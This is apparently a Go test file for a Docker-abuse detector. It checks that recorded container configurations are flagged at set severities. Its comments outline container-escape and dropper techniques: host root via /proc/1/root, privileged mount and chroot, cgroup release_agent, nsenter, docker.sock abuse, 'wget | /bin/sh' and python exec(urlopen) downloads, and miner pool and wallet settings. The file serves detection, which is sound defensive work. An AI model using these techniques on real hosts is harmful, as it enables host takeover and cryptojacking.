package dockerabuse

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// evasion copies the records Docker 29.1 wrote (in a docker:dind
// container) for containers that reach the host in less direct ways than
// "-v /:/host": through a symlink, /proc/1/root, a local volume that is a
// bind mount or a disk, a device, the control socket, the environment or
// the health check.
func evasion(t *testing.T) *checktest.FS {
	t.Helper()
	fs := installed(t)
	src := filepath.Join("testdata", "evasion")
	err := filepath.WalkDir(src, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(src, p)
		fs.File("/var/lib/docker/"+filepath.ToSlash(rel), string(b), 0o600)
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	fs.Symlink("/", "/opt/data") // what atk-symlink mounts
	return fs
}

func TestEvasion(t *testing.T) {
	got := run(t, evasion(t))
	want := map[string]check.Severity{
		// The host's / reached another way: alone it is Review, as "-v /:/mnt" is.
		"atk-procroot": check.Review, // -v /proc/1/root:/h
		"atk-symlink":  check.Review, // -v /opt/data:/h, /opt/data -> /
		"atk-volbind":  check.Review, // a local volume with o=bind,device=/
		"atk-volfrom":  check.Review, // --volumes-from a container with / mounted
		"atk-sleeper":  check.Review, // -v /:/mnt sleep infinity (docker exec does the rest)
		// Sensitive host paths and disks.
		"atk-inlinevol": check.Review, // --mount type=volume,volume-opt=o=bind,volume-opt=device=/etc
		"atk-voldisk":   check.Review, // a local volume with type=ext4,device=/dev/sda1
		"atk-disk":      check.Review, // --device /dev/sda
		// Commands.
		"atk-chrootdot": check.Suspicious, // cd /mnt && chroot .
		"atk-privmount": check.Suspicious, // --privileged, mount /dev/sda1 /h; chroot /h
		"atk-release":   check.Suspicious, // --privileged, cgroup release_agent
		"atk-nsenter":   check.Suspicious, // nsenter -at 1
		"atk-sockrun":   check.Suspicious, // docker.sock, docker run --privileged -v /:/host
		"atk-curlsock":  check.Suspicious, // docker.sock, curl --unix-socket ... containers/create
		"atk-kinsing":   check.Suspicious,
		"atk-binsh":     check.Suspicious, // wget ... | /bin/sh
		"atk-pool":      check.Suspicious, // only a pool and a wallet in the arguments
		"atk-dlrun":     check.Suspicious, // wget http://<ip>/x -O /x; chmod +x /x; /x
		"atk-onion":     check.Suspicious, // download from a Tor hidden service
		"atk-pyexec":    check.Suspicious, // python3 -c exec(urlopen(...))
		"atk-env":       check.Suspicious, // the dropper is in an environment variable
		"atk-envminer":  check.Suspicious, // pool and wallet in the environment
		"atk-health":    check.Suspicious, // the dropper is the health check
		// A tool downloaded by name and started: worth a look, no more.
		"ok-mc": check.Review,
	}
	for name, sev := range want {
		f := checktest.Want(t, got, sev, "container:"+name)
		if f.Reason == "" || f.Verify == "" || f.Benign == "" || f.Title == "" {
			t.Errorf("%s: incomplete finding %+v", name, f)
		}
	}
	// Not reported: a compose-style bind volume of an application
	// directory, a loop device.
	for _, name := range []string{"ok-bindvol", "atk-device"} {
		if fs := checktest.Find(got, "container:"+name); len(fs) != 0 {
			t.Errorf("%s: want nothing, got\n%s", name, checktest.Dump(fs))
		}
	}
	if len(got) != len(want) {
		t.Errorf("want %d findings, got %d\n%s", len(want), len(got), checktest.Dump(got))
	}
	for _, f := range got {
		if strings.Contains(f.Evidence["environment"], "48edfHu7") && f.Key != "container:atk-envminer" {
			t.Errorf("unexpected environment evidence in %s", f.Key)
		}
	}
}
